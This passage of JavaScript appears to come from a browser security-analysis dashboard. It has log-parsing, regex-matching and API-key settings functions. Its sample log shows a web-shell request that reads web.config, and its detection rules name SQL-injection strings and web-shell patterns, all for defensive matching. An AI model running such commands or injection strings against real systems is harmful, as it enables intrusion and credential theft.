192.168.12.80 - - [24/Jun/2026:08:16:11] "GET /css/main.css HTTP/1.1" 200 15200
198.51.100.55 - - [24/Jun/2026:08:16:42] "GET /uploads/images/shell.aspx?cmd=cat%20C:\\web.config HTTP/1.1" 200 4522`
};

function loadSampleLogs() {
    const val = document.getElementById('log-profile-select').value;
    const ruleInput = document.getElementById('log-rule-keyword');
    const logInput = document.getElementById('log-raw-input');
    
    if (!val) return;
    
    logInput.value = SAMPLE_LOGS[val];
    
    if (val === 'bruteforce') {
        ruleInput.value = "Failed password|Invalid user";
    } else if (val === 'sqli') {
        ruleInput.value = "UNION SELECT|OR '1'='1";
    } else if (val === 'webshell') {
        ruleInput.value = "shell\\.aspx|cmd=";
    }
}

// Parse text area logs based on selected keywords / regex rules
function parseLogs() {
    const rawInput = document.getElementById('log-raw-input').value.trim();
    const query = document.getElementById('log-rule-keyword').value.trim();
    
    if (!rawInput) {
        alert("Please paste some log content or select a sample profile first!");
        return;
    }
    
    document.getElementById('empty-logs-state').classList.add('hidden');
    document.getElementById('logs-results-content').classList.remove('hidden');
    
    const lines = rawInput.split('\n');
    const highlightedView = document.getElementById('log-highlighted-view');
    highlightedView.innerHTML = '';
    
    let matchCount = 0;
    const uniqueIPs = new Set();
    const ipRegex = /\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/g;
    
    // RegEx compiling
    let regex = null;
    if (query) {
        try {
            regex = new RegExp(query, 'i');
        } catch (e) {
            alert("Invalid regex pattern! Using literal string match instead.");
        }
    }
    
    lines.forEach((line, index) => {
        if (!line.trim()) return;
        
        let isMatch = false;
        if (regex) {
            isMatch = regex.test(line);
        } else if (query) {
            isMatch = line.toLowerCase().includes(query.toLowerCase());
        }
        
        // Find IPs inside log line
        let ipMatch;
        while ((ipMatch = ipRegex.exec(line)) !== null) {
            uniqueIPs.add(ipMatch[0]);
        }
        
        const lineEl = document.createElement('div');
        lineEl.className = `log-line${isMatch ? ' matched' : ''}`;
        lineEl.textContent = `[Line ${index + 1}] ${line}`;
        
        if (isMatch) matchCount++;
        highlightedView.appendChild(lineEl);
    });
    
    // Set statistics output
    document.getElementById('log-stat-total').textContent = lines.length;
    document.getElementById('log-stat-matches').textContent = matchCount;
    document.getElementById('log-stat-ips').textContent = uniqueIPs.size;
}

function clearLogs() {
    document.getElementById('log-raw-input').value = '';
    document.getElementById('log-rule-keyword').value = '';
    document.getElementById('log-profile-select').value = '';
    
    document.getElementById('empty-logs-state').classList.remove('hidden');
    document.getElementById('logs-results-content').classList.add('hidden');
}

// -------------------------------------------------------------
// Settings / Integrations Config Panel
// -------------------------------------------------------------

function toggleSimulatedMode() {
    simulatedMode = document.getElementById('settings-toggle-simulated').checked;
    const apiKeysSection = document.getElementById('api-keys-section');
    const apiStatusText = document.getElementById('api-status-text');
    const pulseDot = document.querySelector('.pulse-dot');
    
    if (simulatedMode) {
        apiKeysSection.classList.add('disabled');
        apiStatusText.textContent = "Simulated Mode (No API keys required)";
        pulseDot.className = "pulse-dot green";
    } else {
        apiKeysSection.classList.remove('disabled');
        apiStatusText.textContent = "Production API Live Request Mode";
        pulseDot.className = "pulse-dot orange";
    }
}

// Show / hide masked password credentials keys input text values
function togglePasswordVisibility(inputId) {
    const input = document.getElementById(inputId);
    const icon = input.nextElementSibling.querySelector('i');
    
    if (input.type === 'password') {
        input.type = 'text';
        icon.className = "fa-solid fa-eye-slash";
    } else {
        input.type = 'password';
        icon.className = "fa-solid fa-eye";
    }
}

function saveSettings() {
    const isSimulated = document.getElementById('settings-toggle-simulated').checked;
    const vtKey = document.getElementById('settings-key-vt').value.trim();
    const abuseKey = document.getElementById('settings-key-abuse').value.trim();
    const shodanKey = document.getElementById('settings-key-shodan').value.trim();
    
    localStorage.setItem('settings_simulated_mode', isSimulated);
    localStorage.setItem('api_key_vt', vtKey);
    localStorage.setItem('api_key_abuse', abuseKey);
    localStorage.setItem('api_key_shodan', shodanKey);
    
    simulatedMode = isSimulated;
    alert("Configuration parameters saved successfully to local storage!");
    
    // Refresh enrichment content if active
    if (activeAlert) {
        selectAlert(activeAlert.id);
    }
}

function loadSettings() {
    const isSimulatedVal = localStorage.getItem('settings_simulated_mode');
    // Default mode is simulated (true)
    simulatedMode = isSimulatedVal !== null ? (isSimulatedVal === 'true') : true;
    
    document.getElementById('settings-toggle-simulated').checked = simulatedMode;
    toggleSimulatedMode();
    
    document.getElementById('settings-key-vt').value = localStorage.getItem('api_key_vt') || '';
    document.getElementById('settings-key-abuse').value = localStorage.getItem('api_key_abuse') || '';
    document.getElementById('settings-key-shodan').value = localStorage.getItem('api_key_shodan') || '';
}

function resetSettings() {
    if (confirm("Restore API integration configurations to default settings?")) {
        localStorage.removeItem('settings_simulated_mode');
        localStorage.removeItem('api_key_vt');
        localStorage.removeItem('api_key_abuse');
        localStorage.removeItem('api_key_shodan');
        
        loadSettings();
    }
}
